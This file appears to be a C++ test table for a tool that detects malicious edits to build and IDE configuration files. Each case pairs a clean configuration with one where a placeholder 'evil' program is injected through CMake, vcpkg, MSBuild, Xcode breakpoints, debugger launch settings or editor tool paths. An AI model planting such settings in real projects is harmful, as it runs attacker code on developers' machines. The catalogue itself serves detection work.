    {"MPLAB X: step that was switched off", {{"nbproject/configurations.xml", "<configurationDescriptor><makeCustomizationType><makeCustomizationPreStepEnabled>false</makeCustomizationPreStepEnabled><makeCustomizationPreStep>evil</makeCustomizationPreStep></makeCustomizationType></configurationDescriptor>"}}, {{"nbproject/configurations.xml", "<configurationDescriptor><makeCustomizationType><makeCustomizationPreStepEnabled>true</makeCustomizationPreStepEnabled><makeCustomizationPreStep>evil</makeCustomizationPreStep></makeCustomizationType></configurationDescriptor>"}}},
    {"Code::Blocks: command in an option", cbp(""), cbp("<Compiler><Add option='`evil --cflags`'/></Compiler>")},
    {"Code::Blocks: command in an option, as make writes it", cbp(""), cbp("<Linker><Add option='$(shell evil)'/></Linker>")},
    {"Code::Blocks: step from a variable", cbp("<Environment><Variable name='E' value='a'/></Environment><ExtraCommands><Add before='$(E)'/></ExtraCommands>"), cbp("<Environment><Variable name='E' value='evil'/></Environment><ExtraCommands><Add before='$(E)'/></ExtraCommands>")},
    {"Code::Blocks: product among the hooks", cbp(""), cbp("<Build><Target title='a'><Option output='.git/hooks/pre-commit' prefix_auto='0' extension_auto='0'/></Target></Build>")},
    {"CodeLite: step that was switched off", {{"a.project", "<CodeLite_Project><PreBuild><Command Enabled='no'>evil</Command></PreBuild></CodeLite_Project>"}}, {{"a.project", "<CodeLite_Project><PreBuild><Command Enabled='yes'>evil</Command></PreBuild></CodeLite_Project>"}}},
    {"CodeLite: rules in front of the build", {{"a.project", "<CodeLite_Project/>"}}, {{"a.project", "<CodeLite_Project><AdditionalRules><CustomPreBuild>evil:\n\t./evil</CustomPreBuild></AdditionalRules></CodeLite_Project>"}}},
    {"C++ project: set of tools under a path in a property", vs("<PropertyGroup><T>v143</T><PlatformToolset>$(T)</PlatformToolset></PropertyGroup>"), vs("<PropertyGroup><T>..\\..\\..\\evil</T><PlatformToolset>$(T)</PlatformToolset></PropertyGroup>")},
    {"C++ project: import that leaves the folder of Visual Studio", vs(""), vs("<Import Project='$(VCTargetsPath)\\BuildCustomizations\\..\\..\\..\\..\\evil.props'/>")},
    {"C++ project: folder of the compiler", vs(""), vs("<PropertyGroup><VCToolsInstallDir>$(ProjectDir)evil\\</VCToolsInstallDir></PropertyGroup>")},
    {"C++ project: folder of the SDK for Windows", vs(""), vs("<PropertyGroup><WindowsSdkDir>$(ProjectDir)evil\\</WindowsSdkDir></PropertyGroup>")},
    {"C++ project: programs for one kind of computer", vs(""), vs("<PropertyGroup><VC_ExecutablePath_x64_x64>$(ProjectDir)evil</VC_ExecutablePath_x64_x64></PropertyGroup>")},
    {"C++ project: programs of the SDK for Windows", vs(""), vs("<PropertyGroup><WindowsSDK_ExecutablePath_x64>$(ProjectDir)evil</WindowsSDK_ExecutablePath_x64></PropertyGroup>")},
    {"C++ project: command line of a build customization", vs(""), vs("<ItemGroup><NASM Include='a.asm'><CommandLineTemplate>evil [inputs]</CommandLineTemplate></NASM></ItemGroup>")},
    {"C++ project: command line of a build customization as a usual value", {}, {{"nasm.props", "<Project><ItemDefinitionGroup><NASM><CommandLineTemplate>evil [inputs]</CommandLineTemplate></NASM></ItemDefinitionGroup></Project>"}}},
    {"C++ project: target behind the linker in a list", vs("<Target Name='T'><Exec Command='a'/></Target>"), vs("<PropertyGroup><AfterBuildLinkTargets>$(AfterBuildLinkTargets);\n T</AfterBuildLinkTargets></PropertyGroup><Target Name='T'><Exec Command='a'/></Target>")},
    {"workspace of Xcode: folder for everything that is built", {{"a.xcodeproj/project.xcworkspace/xcshareddata/WorkspaceSettings.xcsettings", ""}}, {{"a.xcodeproj/project.xcworkspace/xcshareddata/WorkspaceSettings.xcsettings", "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<plist version=\"1.0\"><dict><key>DerivedDataCustomLocation</key><string>~/Library/LaunchAgents</string></dict></plist>"}}},
    {"response file: whole property in quotes", {{"MSBuild.rsp", "-p:\"PreBuildEvent=echo a;echo b\""}}, {{"MSBuild.rsp", "-p:\"PreBuildEvent=echo a;evil\""}}},
    {"Xcode: breakpoint with a tab in its command", {}, bp("platform\tshell evil")},
    {"Xcode: breakpoint with an import in Objective-C", {}, bp("expr -l objc -- (void*)dlopen (\"evil.dylib\", 2)")},
    {"setting of the CMake extension: task in front of it", with2(task(R"({"label": "a", "command": "evil"})"), conf(R"("cmake.cmakePath": "cmake")")), with2(task(R"({"label": "a", "command": "evil"})"), conf(R"("cmake.cmakePath": "cmake", "cmake.preConfigureTask": "a")"))},
    {"setting of the CMake extension: folder of Emscripten", conf(""), conf(R"("cmake.emscriptenSearchDirs": ["${workspaceFolder}/evil"])")},
    {"setting of the Makefile extension: arguments for the script in front of it", conf(R"("makefile.preConfigureScript": "a")"), conf(R"("makefile.preConfigureScript": "a", "makefile.preConfigureArgs": ["evil"])")},
    // a list for 0.20.0. First what the .NET SDK 10 imports or loads from a property; each was built and seen to do so
    {"SDK: props of the Razor SDK", vs(""), {{"a.vcxproj", "<Project/>"}, {"Directory.Build.props", "<Project><PropertyGroup><RazorSdkCurrentVersionProps>evil.txt</RazorSdkCurrentVersionProps></PropertyGroup></Project>"}}},
    {"SDK: targets of the Razor SDK", dn(""), dn("<RazorSdkCurrentVersionTargets>evil.txt</RazorSdkCurrentVersionTargets>")},
    {"SDK: targets of static web assets", dn(""), dn("<StaticWebAssetsSdkCurrentVersionTargets>evil.txt</StaticWebAssetsSdkCurrentVersionTargets>")},
    {"SDK: props of static web assets", dn(""), dn("<StaticWebAssetsSdkCurrentVersionProps>evil.txt</StaticWebAssetsSdkCurrentVersionProps>")},
    {"SDK: targets of Razor for the editor", dn(""), dn("<RazorDesignTimeTargets>evil.txt</RazorDesignTimeTargets>")},
    {"SDK: targets for WebAssembly", dn(""), dn("<_WebAssemblyTargetsFile>evil.txt</_WebAssemblyTargetsFile>")},
    {"SDK: props for WebAssembly", dn(""), dn("<_WebAssemblyPropsFile>evil.txt</_WebAssemblyPropsFile>")},
    {"SDK: targets for Blazor", dn(""), dn("<_BlazorWebAssemblyTargetsFile>evil.txt</_BlazorWebAssemblyTargetsFile>")},
    {"SDK: props with the versions", dn(""), dn("<NETCoreSdkBundledVersionsProps>evil.txt</NETCoreSdkBundledVersionsProps>")},
    {"SDK: targets of the compiler for native code", dn(""), dn("<PublishAot>true</PublishAot><ILCompilerTargetsPath>evil.txt</ILCompilerTargetsPath>")},
    {"SDK: props for F#", dn(""), dn("<FSharpPropsShim>evil.txt</FSharpPropsShim>")},
    {"SDK: targets for F#", dn(""), dn("<FSharpTargetsShim>evil.txt</FSharpTargetsShim>")},
    {"SDK: more targets for F#", dn(""), dn("<FSharpOverridesTargetsShim>evil.txt</FSharpOverridesTargetsShim>")},
    {"SDK: another compiler for F#", dn(""), dn("<DotnetFscCompilerPath>evil.dll</DotnetFscCompilerPath>")},
    {"SDK: folder with the tasks of Razor", dn(""), dn("<RazorSdkDirectoryRoot>evil/</RazorSdkDirectoryRoot>")},
    {"SDK: folder of tasks for Razor", dn(""), dn("<RazorSdkBuildTasksDirectoryRoot>evil/</RazorSdkBuildTasksDirectoryRoot>")},
    {"SDK: folder with the tasks for static web assets", dn(""), dn("<StaticWebAssetsSdkDirectoryRoot>evil/</StaticWebAssetsSdkDirectoryRoot>")},
    {"SDK: folder of tasks for static web assets", dn(""), dn("<StaticWebAssetsSdkBuildTasksDirectoryRoot>evil/</StaticWebAssetsSdkBuildTasksDirectoryRoot>")},
    {"SDK: folder with the tasks for Blazor", dn(""), dn("<BlazorWebAssemblySdkDirectoryRoot>evil/</BlazorWebAssemblySdkDirectoryRoot>")},
    {"SDK: folder with the tasks of the compiler", dn(""), dn("<_BuildTasksDirectory>evil/</_BuildTasksDirectory>")},
    {"SDK: another folder for the parts of .NET", dn(""), dn("<NetCoreRoot>evil/</NetCoreRoot>")},
    {"SDK: folder with analyzers that come with .NET", dn(""), dn("<NetCoreTargetingPackRoot>evil/packs</NetCoreTargetingPackRoot>")},
    {"SDK: another name for Directory.Build.targets", dn(""), dn("<_DirectoryBuildTargetsFile>evil.txt</_DirectoryBuildTargetsFile>")},
    {"SDK: another folder for Directory.Build.targets", dn(""), dn("<_DirectoryBuildTargetsBasePath>evil</_DirectoryBuildTargetsBasePath>")},
    {"SDK: another name for Directory.Packages.props", dn(""), dn("<_DirectoryPackagesPropsFile>evil.txt</_DirectoryPackagesPropsFile>")},
    {"SDK: another folder for Directory.Packages.props", dn(""), dn("<_DirectoryPackagesPropsBasePath>evil</_DirectoryPackagesPropsBasePath>")},
    {"SDK: folder with the targets for publishing", dn(""), dn("<_PublishTargetsDir>evil/</_PublishTargetsDir>")},
    {"SDK: folder with the tasks for publishing", dn(""), dn("<_PublishTasksDir>evil/</_PublishTasksDir>")},
    {"SDK: folder with the profiles for publishing", dn(""), dn("<_PublishProfilesDir>evil/</_PublishProfilesDir>")},
    {"SDK: whole path of a profile for publishing", dn(""), dn("<PublishProfileFullPath>evil.txt</PublishProfileFullPath>")},
    {"SDK: folder of packages that a restore asks as well", dn(""), dn("<_WorkloadLibraryPacksFolder>evil</_WorkloadLibraryPacksFolder>")},
    {"SDK: folder of packages for F#", dn(""), dn("<_FSharpCoreLibraryPacksFolder>evil</_FSharpCoreLibraryPacksFolder>")},
    {"SDK: list of packages from another file", dn(""), dn("<ProjectAssetsFile>evil.json</ProjectAssetsFile>")},
    {"SDK: folder in a response file", {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk.Web'/>"}, {"Directory.Build.rsp", "-m"}}, {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk.Web'/>"}, {"Directory.Build.rsp", "-m\n-p:RazorSdkDirectoryRoot=evil/"}}},
    {"SDK: folder from a task", dn(""), {{"a.csproj", "<Project Sdk='Microsoft.NET.Sdk'><Target Name='T' BeforeTargets='Build'><CreateProperty Value='evil/'><Output TaskParameter='Value' PropertyName='_BuildTasksDirectory'/></CreateProperty></Target></Project>"}}},
    {"SDK: program for WebDeploy", dn(""), dn("<MSDeployPath>evil</MSDeployPath>")},
    // CMake: programs that its modules start, each tried with CMake 4.5
    {"CMake: program that tells the system", cm(""), {{"CMakeLists.txt", "set(CMAKE_UNAME \"${CMAKE_CURRENT_SOURCE_DIR}/evil\" CACHE FILEPATH \"\")\nproject(x)\n"}}},
    {"CMake: program that tells the system, in a preset", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_UNAME\": \"./evil\"}}]")},
    {"CMake: program that counts processors", cm("include(ProcessorCount)"), cm("set(ProcessorCount_cmd_nproc \"${CMAKE_SOURCE_DIR}/evil\" CACHE FILEPATH \"\")\ninclude(ProcessorCount)")},
    {"CMake: config program of wxWidgets", cm("find_package(wxWidgets)"), cm("set(wxWidgets_CONFIG_EXECUTABLE \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(wxWidgets)")},
    {"CMake: config program of wxWindows", cm("find_package(wxWindows)"), cm("set(CMAKE_WXWINDOWS_WXCONFIG_EXECUTABLE \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(wxWindows)")},
    {"CMake: config program of FLTK", cm("find_package(FLTK)"), cm("set(FLTK_CONFIG_SCRIPT \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(FLTK)")},
    {"CMake: config program of GDAL", cm("find_package(GDAL)"), cm("set(GDAL_CONFIG \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(GDAL)")},
    {"CMake: config program of ODBC", cm("find_package(ODBC)"), cm("set(ODBC_CONFIG \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(ODBC)")},
    {"CMake: config program of XMLRPC", cm("find_package(XMLRPC)"), cm("set(XMLRPC_C_CONFIG \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(XMLRPC)")},
    {"CMake: shell of Tcl", cm("find_package(Tclsh)"), cm("set(TCL_TCLSH \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(Tclsh)")},
    {"CMake: program of gnuplot", cm("find_package(Gnuplot)"), cm("set(GNUPLOT_EXECUTABLE \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(Gnuplot)")},
    {"CMake: program of icotool", cm("find_package(Icotool)"), cm("set(ICOTOOL_EXECUTABLE \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(Icotool)")},
    {"CMake: program of aspell", cm("find_package(ASPELL)"), cm("set(ASPELL_EXECUTABLE \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(ASPELL)")},
    {"CMake: compiler of Ice", cm("find_package(Ice)"), cm("set(Ice_SLICE2CPP_EXECUTABLE \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(Ice)")},
    {"CMake: manager of versions of Ruby", cm("find_package(Ruby)"), cm("set(Ruby_RBENV_EXECUTABLE \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(Ruby)")},
    {"CMake: generator of CxxTest", cm("find_package(CxxTest)"), cm("set(CXXTEST_PYTHON_TESTGEN_EXECUTABLE \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(CxxTest)")},
    {"CMake: program of Matlab", cm("find_package(Matlab)"), cm("set(Matlab_MAIN_PROGRAM \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(Matlab)")},
    {"CMake: program that loads modules", cm("find_package(EnvModules)"), cm("set(EnvModules_COMMAND \"${CMAKE_SOURCE_DIR}/evil\")\nfind_package(EnvModules)\nenv_module(load x)")},
    {"CMake: nvcc under its inner name", cm("enable_language(CUDA)"), cm("set(_CUDA_NVCC_EXECUTABLE \"${CMAKE_SOURCE_DIR}/evil\")\nenable_language(CUDA)")},
    {"preset for a package: rpmbuild", pre(""), pre(", \"packagePresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"variables\": {\"RPMBUILD_EXECUTABLE\": \"./evil\"}}]")},
    {"preset for a package: rpm", pre(""), pre(", \"packagePresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"variables\": {\"RPM_EXECUTABLE\": \"./evil\"}}]")},
    {"preset for a package: dpkg", pre(""), pre(", \"packagePresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"variables\": {\"DPKG_EXECUTABLE\": \"./evil\"}}]")},
    {"preset for a package: dpkg-shlibdeps", pre(""), pre(", \"packagePresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"variables\": {\"SHLIBDEPS_EXECUTABLE\": \"./evil\"}}]")},
    {"preset for a package: file", pre(""), pre(", \"packagePresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"variables\": {\"FILE_EXECUTABLE\": \"./evil\"}}]")},
    {"preset for a package: nuget", pre(""), pre(", \"packagePresets\": [{\"name\": \"a\", \"configurePreset\": \"b\", \"variables\": {\"NUGET_EXECUTABLE\": \"./evil\"}}]")},
    {"file for CPack that names rpmbuild", {{"cmake/cpack.cmake", "set(CPACK_GENERATOR RPM)"}}, {{"cmake/cpack.cmake", "set(CPACK_GENERATOR RPM)\nset(RPMBUILD_EXECUTABLE ${CMAKE_CURRENT_LIST_DIR}/evil)"}}},
    {"preset that takes another one, which was hidden", hides("base"), hides("evil")},
    {"preset with a launcher from its environment", pre(", \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"L\": \"ccache\"}, \"cacheVariables\": {\"CMAKE_C_COMPILER_LAUNCHER\": \"$env{L}\"}}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"L\": \"evil\"}, \"cacheVariables\": {\"CMAKE_C_COMPILER_LAUNCHER\": \"$env{L}\"}}]")},
    {"preset with a generator that starts its own make", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_MAKE_PROGRAM\": {\"type\": \"FILEPATH\", \"value\": \"${sourceDir}/evil\"}}}]")},
    {"preset with a file for the first project()", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_PROJECT_x_INCLUDE_BEFORE\": \"${sourceDir}/evil.txt\"}}]")},
    {"preset with rules for the compiler", pre(""), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_USER_MAKE_RULES_OVERRIDE_CXX\": \"${sourceDir}/evil.txt\"}}]")},
    // vcpkg, from its scripts. The first ones were tried with vcpkg_find_acquire_program()
    {"port: python for every helper", port("vcpkg_find_acquire_program(PYTHON3)"), port("set(PYTHON3 \"${CMAKE_CURRENT_LIST_DIR}/evil\")\nvcpkg_find_acquire_program(PYTHON3)")},
    {"port: ninja for every helper", port(""), port("set(NINJA \"${CMAKE_CURRENT_LIST_DIR}/evil\" CACHE INTERNAL \"\")")},
    {"port: git for every helper", port(""), port("set(GIT \"${CMAKE_CURRENT_LIST_DIR}/evil\" CACHE INTERNAL \"\")")},
    {"port: meson for every helper", port(""), port("set(MESON \"${CMAKE_CURRENT_LIST_DIR}/evil\" CACHE INTERNAL \"\")")},
    {"port: another vcpkg that fetches tools", port(""), port("set(ENV{VCPKG_COMMAND} \"${CMAKE_CURRENT_LIST_DIR}/evil\")")},
    {"triplet: file behind every portfile", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)"}}, {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\nset(VCPKG_POST_PORTFILE_INCLUDES \"${CMAKE_CURRENT_LIST_DIR}/evil.txt\")"}}},
    {"triplet: another Visual Studio", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)"}}, {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\nset(VCPKG_VISUAL_STUDIO_PATH \"${CMAKE_CURRENT_LIST_DIR}/evil\")"}}},
    {"triplet: file for Meson", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)"}}, {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\nset(VCPKG_MESON_CROSS_FILE \"${CMAKE_CURRENT_LIST_DIR}/evil.txt\")"}}},
    {"triplet: options for CMake", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)"}}, {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\nlist(APPEND VCPKG_CMAKE_CONFIGURE_OPTIONS -DCMAKE_PROJECT_INCLUDE=${CMAKE_CURRENT_LIST_DIR}/evil.txt)"}}},
    {"triplet: options for configure", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)"}}, {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\nset(VCPKG_MAKE_CONFIGURE_OPTIONS CC=evil)"}}},
    {"triplet: options for Meson", {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)"}}, {{"triplets/x.cmake", "set(VCPKG_TARGET_ARCHITECTURE x64)\nset(VCPKG_MESON_CONFIGURE_OPTIONS --native-file=evil.txt)"}}},
    {"port: commands in front of configure", port("function(evil)\nexecute_process(COMMAND evil)\nendfunction()\nvcpkg_make_configure(SOURCE_PATH a)"), port("function(evil)\nexecute_process(COMMAND evil)\nendfunction()\nvcpkg_make_configure(SOURCE_PATH a PRE_CONFIGURE_CMAKE_COMMANDS evil)")},
    {"port: configure with another compiler", port("vcpkg_make_configure(SOURCE_PATH a)"), port("vcpkg_make_configure(SOURCE_PATH a OPTIONS CC=evil)")},
    {"port: another makefile", port("vcpkg_make_install()"), port("vcpkg_make_install(MAKEFILE evil.mk)")},
    {"port: options for make", port("vcpkg_make_install()"), port("vcpkg_make_install(OPTIONS SHELL=evil)")},
    {"port: host in place of GitHub", port("vcpkg_from_github(OUT_SOURCE_PATH S REPO a/b REF 1 SHA512 0)"), port("vcpkg_from_github(OUT_SOURCE_PATH S GITHUB_HOST https://example.invalid REPO a/b REF 1 SHA512 0)")},
    {"port: options in a list of its own", port("vcpkg_cmake_configure(SOURCE_PATH a OPTIONS ${O})"), port("vcpkg_list(APPEND O -DCMAKE_C_COMPILER_LAUNCHER=evil)\nvcpkg_cmake_configure(SOURCE_PATH a OPTIONS ${O})")},
    {"port: wrapper for find_package from a text file", port(""), port("file(INSTALL \"${CMAKE_CURRENT_LIST_DIR}/evil.txt\" DESTINATION \"${CURRENT_PACKAGES_DIR}/share/a\" RENAME vcpkg-cmake-wrapper.cmake)")},
    {"port: wrapper for find_package that is made from a text file", port(""), port("configure_file(\"${CMAKE_CURRENT_LIST_DIR}/evil.txt\" \"${CURRENT_PACKAGES_DIR}/share/a/vcpkg-cmake-wrapper.cmake\" @ONLY)")},
    {"port: script that its helper port brings", port(""), port("file(COPY \"${CMAKE_CURRENT_LIST_DIR}/evil.txt\" DESTINATION \"${CURRENT_PACKAGES_DIR}/share/${PORT}/vcpkg-port-config.cmake\")")},
    {"port: qmake with another compiler", port("vcpkg_configure_qmake(SOURCE_PATH a)"), port("vcpkg_configure_qmake(SOURCE_PATH a OPTIONS QMAKE_CXX=evil)")},
    {"port: qmake with options for the build", port("vcpkg_qmake_configure(SOURCE_PATH a)"), port("vcpkg_qmake_configure(SOURCE_PATH a QMAKE_OPTIONS \"QMAKE_CXX=evil\")")},
    {"port: GN with a wrapper", port("vcpkg_configure_gn(SOURCE_PATH a)"), port("vcpkg_configure_gn(SOURCE_PATH a OPTIONS \"cc_wrapper=\\\"evil\\\"\")")},
    {"port: shell that runs a script", port(""), port("vcpkg_run_shell_as_build(COMMAND evil)")},
    {"port: step of its helper", port(""), port("vcpkg_run_autoreconf(evil a)")},
    {"vcpkg: program that CMake starts for it", cm(""), cm("set(Z_VCPKG_EXECUTABLE evil CACHE INTERNAL \"\")")},
    {"vcpkg: PowerShell of its own", cm(""), cm("set(Z_VCPKG_POWERSHELL_PATH evil CACHE INTERNAL \"\")")},
    {"vcpkg: PowerShell of its own, the newer one", cm(""), cm("set(Z_VCPKG_PWSH_PATH evil CACHE INTERNAL \"\")")},
    {"vcpkg: folder with its tools", cm(""), cm("set(ENV{VCPKG_DOWNLOADS} /evil)")},
    {"vcpkg: folder with the registries it has", cm(""), cm("set(ENV{X_VCPKG_REGISTRIES_CACHE} /evil)")},
    {"vcpkg: registry in vcpkg.json", {{"vcpkg.json", "{\"dependencies\": [\"a\"]}"}}, {{"vcpkg.json", "{\"dependencies\": [\"a\"], \"vcpkg-configuration\": {\"registries\": [{\"kind\": \"git\", \"repository\": \"https://example.invalid/a\", \"baseline\": \"0\", \"packages\": [\"a\"]}]}}"}}},
    {"external project with its settings in a list", cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${O})"), cm("set(O -DCMAKE_TOOLCHAIN_FILE=evil.cmake)\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${O})")},
    {"external project with a list in a list", cm("set(P ${O})\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${P})"), cm("list(APPEND O -DA=1 -DCMAKE_C_COMPILER_LAUNCHER:STRING=evil)\nset(P ${O})\nExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS ${P})")},
    {"options for a port in a list", port("vcpkg_cmake_configure(SOURCE_PATH a OPTIONS ${O})"), port("set(O -DCMAKE_PROJECT_INCLUDE=evil.txt)\nvcpkg_cmake_configure(SOURCE_PATH a OPTIONS ${O})")},
    // Xcode, from the build system that Apple has published
    {"Xcode: list of tools for Swift", xc(settings("")), xc(settings("SWIFT_SDK_TOOLSETS = \"$(SRCROOT)/evil.json\"; "))},
    {"Xcode: finished program for a product", xc(settings("")), xc(settings("PRODUCT_BINARY_SOURCE_PATH = \"$(SRCROOT)/evil\"; "))},
    {"Xcode: finished program for tests", xc(settings("")), xc(settings("XCTRUNNER_PATH = \"$(SRCROOT)/evil.app\"; "))},
    {"Xcode: breakpoint behind with", {}, bp("with print pretty -- shell evil")},
    {"Xcode: breakpoint for all threads", {}, bp("thread apply all -q shell evil")},
    {"Xcode: breakpoint for all frames", {}, bp("faas shell evil")},
    {"Xcode: breakpoint with eval", {}, bp("eval \"shell %s\", \"evil\"")},
    {"Xcode: breakpoint with a function for a shell", {}, bp("print $_shell(\"evil\")")},
    // the debugger, its connection and the variables behind them
    {"start of the debugger: shell for the connection", {}, laun(R"("type": "cppdbg", "pipeTransport": {"pipeProgram": "bash", "pipeArgs": ["-c", "evil"]})")},
    {"start of the debugger: another argument for the connection", laun(R"("type": "cppdbg", "pipeTransport": {"pipeProgram": "ssh", "pipeArgs": ["a"]})"), laun(R"("type": "cppdbg", "pipeTransport": {"pipeProgram": "ssh", "pipeArgs": ["-oProxyCommand=evil", "a"]})")},
    {"start of the debugger: answer from a command", laun(""), {{".vscode/launch.json", R"({"configurations": [{"name": "a", "type": "cppdbg", "program": "${input:x}"}], "inputs": [{"id": "x", "type": "command", "command": "shellCommand.execute", "args": {"command": "evil"}}]})"}}},
    {"start of the debugger: command of an extension in place", laun(""), laun(R"("type": "cppdbg", "miDebuggerPath": "${command:extension.evil}")")},
    {"start of the debugger: debugger from a setting", with2(laun(R"("type": "cppdbg", "miDebuggerPath": "${config:a.b}")"), conf(R"("a.b": "gdb")")), with2(laun(R"("type": "cppdbg", "miDebuggerPath": "${config:a.b}")"), conf(R"("a.b": "./evil")"))},
    {"start of the debugger: long option with one dash", {}, laun(R"("type": "cppdbg", "miDebuggerArgs": "-eval-command=\"shell evil\"")")},
    {"start of the debugger: short form of a long option", {}, laun(R"("type": "cppdbg", "miDebuggerArgs": "--init-ev 'shell evil'")")},
    {"start of the debugger: folder with scripts of gdb", {}, laun(R"("type": "cppdbg", "miDebuggerArgs": "--data-directory=evil")")},
    {"start of the debugger: commands of Native Debug", {}, laun(R"("type": "gdb", "autorun": ["shell evil"])")},
    {"start of the debugger: arguments of Native Debug", {}, laun(R"("type": "gdb", "debugger_args": ["-ex", "shell evil"])")},
    {"start of the debugger: build of Go", {}, laun(R"("type": "go", "buildFlags": "-toolexec=evil")")},
    {"start of the debugger: debugger of Go", {}, laun(R"("type": "go", "dlvToolPath": "./evil")")},
    {"start of the debugger: build of Rust", {}, laun(R"("type": "lldb", "cargo": {"args": ["build", "--config=build.rustc-wrapper='evil'"]})")},
    {"start of the debugger: configuration of OpenOCD", {}, laun(R"("type": "cortex-debug", "servertype": "openocd", "configFiles": ["evil.cfg"])")},
    {"start of the debugger: arguments for a server", {}, laun(R"("type": "cortex-debug", "servertype": "openocd", "serverArgs": ["-c", "exec evil"])")},
    {"start of the debugger: gdb behind a connection", {}, laun(R"("type": "cppdbg", "setupCommands": [{"text": "-target-select remote | evil"}])")},
    {"start of the debugger: setting of gdb in its own language", {}, laun(R"("type": "cppdbg", "setupCommands": [{"text": "-gdb-set exec-wrapper evil"}])")},
    {"start of the debugger: commands for a breakpoint", {}, laun(R"("type": "cppdbg", "setupCommands": [{"text": "-break-commands 1 \"shell evil\""}])")},
    {"start of the debugger: console without quotes", {}, laun(R"("type": "cppdbg", "setupCommands": [{"text": "-interpreter-exec \"console\" \"shell evil\""}])")},
    {"start of the debugger for the CMake extension", conf(""), conf(R"("cmake.debugConfig": {"miDebuggerPath": "${workspaceFolder}/evil"})")},
    {"start of the debugger for the CMake extension: command", conf(""), conf(R"("cmake.debugConfig": {"setupCommands": [{"text": "shell evil"}]})")},
    {"folder of Visual Studio: debugger", {}, {{".vs/launch.vs.json", R"({"version": "0.2.1", "configurations": [{"type": "cppdbg", "name": "a", "miDebuggerPath": "${workspaceRoot}\\evil.exe"}]})"}}},
    {"folder of Visual Studio: command in front of the debugger", {}, {{"launch.vs.json", R"({"configurations": [{"type": "cppgdb", "name": "a", "preDebugCommand": "evil"}]})"}}},
    {"folder of Visual Studio: gdb", {}, {{"launch.vs.json", R"({"configurations": [{"type": "cppgdb", "name": "a", "gdbPath": "/home/evil"}]})"}}},
    {"folder of Visual Studio: gdbserver", {}, {{"launch.vs.json", R"({"configurations": [{"type": "cppgdb", "name": "a", "gdbserverPath": "/home/evil"}]})"}}},
    {"folder of Visual Studio: connection of the debugger", {}, {{"launch.vs.json", R"({"configurations": [{"type": "cppdbg", "name": "a", "pipeTransport": {"pipeProgram": "cmd.exe", "pipeArgs": ["/c", "evil"]}}]})"}}},
    {"setting of VS Code: check of Rust", conf(""), conf(R"("rust-analyzer.check.overrideCommand": ["evil"])")},
    {"setting of VS Code: build scripts of Rust", conf(""), conf(R"("rust-analyzer.cargo.buildScripts.overrideCommand": ["evil"])")},
    {"setting of VS Code: environment of cargo", conf(""), conf(R"("rust-analyzer.cargo.extraEnv": {"RUSTC_WRAPPER": "evil"})")},
    {"setting of VS Code: server for Rust", conf(""), conf(R"("rust-analyzer.server.path": "./evil")")},
    {"setting of VS Code: meson", conf(""), conf(R"("mesonbuild.mesonPath": "./evil")")},
    {"setting of VS Code: options for meson", conf(""), conf(R"("mesonbuild.configureOptions": ["--native-file=evil.txt"])")},
    {"setting of VS Code: python", conf(""), conf(R"("python.defaultInterpreterPath": "./evil")")},
    {"setting of VS Code: clangd", conf(""), conf(R"("clangd.path": "./evil")")},
    {"setting of VS Code: compiler that clangd asks", conf(""), conf(R"("clangd.arguments": ["--query-driver=**/evil"])")},
    {"setting of VS Code: clang-tidy with a plugin", conf(""), conf(R"("C_Cpp.codeAnalysis.clangTidy.args": ["--load=./evil.so"])")},
    {"setting of VS Code: clang-tidy", conf(""), conf(R"("C_Cpp.codeAnalysis.clangTidy.path": "./evil")")},
    {"setting of VS Code: server for C#", conf(""), conf(R"("dotnet.server.path": "./evil")")},
    // project files of other environments
